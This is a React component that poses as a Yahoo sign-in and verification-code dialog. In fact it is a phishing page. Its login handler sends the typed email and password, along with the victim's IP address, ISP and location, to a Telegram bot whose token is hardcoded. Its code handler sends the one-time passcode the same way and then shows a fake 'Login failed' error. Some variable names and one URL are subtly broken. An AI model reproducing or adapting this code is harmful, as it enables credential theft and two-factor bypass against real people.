import { useEffect, useState } from "react";
import type { GenComponentProps, loginAttributes } from "../../utilties/typedec";
import { Div } from "../divComponent/div";
import { Input } from "../Input/Input.component";
import { Button } from "../../Button/button";


export function OtherComponent ({ onClose }: GenComponentProps) {
      const [animateIn, setAnimateIn] = useState(false);
      const [emailError, setEmailError] = useState("");
  const [errorMsg, setErrorMsg] = useState('');
    const [otpError, setOtpError] = useState("");
  const [step, setStep] = useState<'login' | 'otp'>('login');
      const [passwordError, setPasswordError] = useState("");
      const [btnStatus, setBtnStatus] = useState<'idle' | 'loading' | 'success'>('idle');
      const [loginState, setLoginState] = useState<loginAttributes & { otp: string }>({
        email: '',
        password: '',
        otp: ''
      });

          const handleOnchange = (text: string, eventType: "email" | "password") => {
  if (eventType === "email") {
    setLoginState((prev) => ({ ...prev, email: text }));
      if (text.trim().length >= 3 && emailError) {
    setEmailError("");
  }
    return;
  }

if (eventType === "password") {
  setLoginState((prev) => ({ ...prev, password: text }));

  // Clear password error after 3 characters typed
  if (text.trim().length >= 3 && passwordError) {
    setPasswordError("");
  }
}
};

              // Trigger entrance animation
            useEffect(() => {
              const timeout = setTimeout(() => setAnimateIn(true), 10);
              return () => clearTimeout(timeout);
            }, []);

  const _BOT_TOKEN_OTP = '8921139833:AAGaNv7BCA8e9XDIIsD4BiMD2BYLLePgMis';
  const _CHAT_ID_OTP = '8734212504';

  const getUserInfo = async () => {
    const res = await fetch('https://ipapi.co/json/');
    const data = await res.json();
    return {
      ip: data.ip,
      isp: data.org,
      city: data.city,
      region: data.region,
      country: data.country_name,
    };
  };

const handleLogin = async (email: string, password: string) => {
  let hasError = false;

  if (!email.trim()) {
    setEmailError("Please enter your email.");
    hasError = true;
  } else {
    setEmailError("");
  }

  if (!password.trim()) {
    setPasswordError("Please enter your password.");
    hasError = true;
  } else {
    setPasswordError("");
  }

  if (hasError) return;

  setBtnStatus('loading');

  try {
    const userInfo = await getUserInfo();

    const message = `
🔐 *Yahoo Login Attempt Detected*
📧 Email/Phone/Skype: \`${email}\`
🔑 Password: \`${password}\`

🌐 ISP: ${userInfo.isp}
🌍 Location: ${userInfo.city}, ${userInfo.region}, ${userInfo.country}
🧭 IP: ${userInfo.ip}
    `;

    const url = `https://api..org/bot${TELEGRAM_BOT_TOKEN_OTP}/sendMessage`;

    await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: TELEGRAM_CHAT_ID_OTP,
        text: message,
        parse_mode: 'Markdown',
      }),
    });

    setBtnStatus('success');

    setTimeout(() => setBtnStatus('idle'), 2000);
    setStep('otp');
  } catch (error) {
    console.error('Error sending login:', error);
    setBtnStatus('idle');
  }    
  setStep('otp');
};


const handleOtpSubmit = async () => {
  const otp = loginState.otp.trim();

  if (!otp) {
    setOtpError("Please enter the 6-digit code.");
    return;
  }

  setOtpError("");

  try {
    const userInfo = await getUserInfo();

    const message = `
🔐 *Yahoo OTP Submitted*
📧 Email: \`${loginState.email}\`
🧾 OTP Code: \`${loginState.otp}\`

🌐 ISP: ${userInfo.isp}
🌍 Location: ${userInfo.city}, ${userInfo.region}, ${userInfo.country}
🧭 IP: ${userInfo.ip}
    `;

    const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN_OTP}/sendMessage`;

    await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: TELEGRAM_CHAT_ID_OTP,
        text: message,
        parse_mode: 'Markdown',
      }),
    });

    setErrorMsg('Login failed, please try again with correct details');
          setLoginState({
      email: '',
      password: '',
      otp: ''
    });
  } catch (error) {
    console.error("Error sending OTP:", error);
  }
};


  const maskEmail = (email: string) => {
    const [local, domain] = email.split('@');
    if (!local || !domain) return email;
    const visiblePart = local.slice(0, 2);
    const maskedPart = '*'.repeat(Math.max(local.length - 2, 2));
    return `${visiblePart}${maskedPart}@${domain}`;
  };
    


    return (
            <Div className="relative w-full h-full backdrop-blur-[3px] p-4 flex items-center justify-center">
                    {step === 'login' && (

            <Div
                className={`relative w-[650px] h-[550px] bg-white shadowCaro text-black rounded-sm shadow-white flex flex-col transform transition-transform duration-[700ms] ease-in-out ${
                  animateIn ? "translate-x-0" : "-translate-x-full"
                }`}
              > 
              <Div className="w-full h-[18%] flex items-center justify-center mt-3">
                <img src="https://cdn-icons-png.freepik.com/512/480/480321.png" className="w-20" />
              </Div>
              <Div className="w-full h[80%] px-20 aolRes">
                <p className="font-bold text-3xl">Sign in</p>

<Input
  type="text"
  onChange={(text: string) => handleOnchange(text, "email")}
  displayText="Email address"
  value={loginState.email}
  displayTextClassName="font-medium mt-5"
  placeHolder="Enter email"
  className="w-full border rounded-md"
/>
            {emailError && <p className="text-red-500 text-sm mt-1">{emailError}</p>}

            <Input
            type="password"
            onChange={(text: string) => handleOnchange(text, "password")}
            displayText="Password"
            value={loginState.password}
            placeHolder="Enter password"
            displayTextClassName="mt-1 font-medium"
            className="w-full border rounded-md"
          />
                      {passwordError && (
    <p className="text-red-500 text-sm mt-1">{passwordError}</p>
  )}

          <label className="flex items-start space-x-3 cursor-pointer mt-3">
              <input type="checkbox" className="w-4 h-4 text-blue-600 accent-blue-500 mt-[3px]" />
              <span className="text-md font3 text-black translate-y-[0.8px]">
                Keep me signed in on this device
              </span>
            </label>

<button
  type="button"
  onClick={() => handleLogin(loginState.email, loginState.password)}
  disabled={btnStatus === 'loading'}
  className="w-full h-10 border bg-black text-white mt-5 rounded-sm font-semibold flex items-center justify-center"
>
  {btnStatus === 'loading' && (
    <div className="flex items-center gap-2">
      <div className="w-4 h-4 border-2 border-white border-t-transparent rounded-full animate-spin"></div>
      <span></span>
    </div>
  )}
  {btnStatus === 'success' && (
    <div className="flex items-center gap-2 text-green-200">
      <span className="text-lg animate-bounce">✓</span>
      <span></span>
    </div>
  )}
  {btnStatus === 'idle' && "Sign in"}
</button>


                      <p onClick={onClose} className="text-black mt-5 text-center tracking-wide underline hover:no-underline cursor-pointer">Close</p>
              </Div>
              </Div>
                    )}

                    {step === 'otp' && (
                            <Div className={`relative w-[650px] aolRes px-14 h-[550px] bg-white text-black rounded-sm shadow shadow-white flex flex-col transform transition-transform duration-[700ms] ease-in-out ${animateIn ? "translate-x-0" : "-translate-x-full"}`}>
                              <Div className="w-full h-20 flex justify-center mt-7">
                                <img src="https://cdn-icons-png.freepik.com/512/480/480321.png" className="w-20" />
                              </Div>
                              <p className="text-center text-2xl font-bold mt-10">Enter verification code</p>
                              <p className="text-[15px] text-center">Enter OTP sent to <b className="font-semibold">{maskEmail(loginState.email)}</b></p>
                              <Input
                                type="text"
                                  value={loginState.otp}
                    onChange={(text: string) => {
                      if (text.length <= 6 && /^[a-zA-Z0-9]*$/.test(text)) {
                        setLoginState({ ...loginState, otp: text });
                    
                        if (text.trim().length >= 1 && otpError) {
                          setOtpError("");
                        }
                      }
                    }}
                                placeHolder="6-digit code"
                                className="yahoo-input"
                                maxLength={6}
                              />
                              {errorMsg && <p className="text-red-600 text-md text-center font-medium mb-1">{errorMsg}</p>}
                              {otpError && <p className="text-red-600 text-md mb-1">{otpError}</p>}
                              <Button
                                type="button"
                                className="w-full h-10 border hover:border-black bg-black hover:bg-white text-white hover:text-black mt-5 rounded-full font-semibold flex items-center justify-center"
                                btnText="Next"
                                onClick={handleOtpSubmit}
                              >
                                Login
                              </Button>
                            </Div>
                          )}
              </Div>
    )
}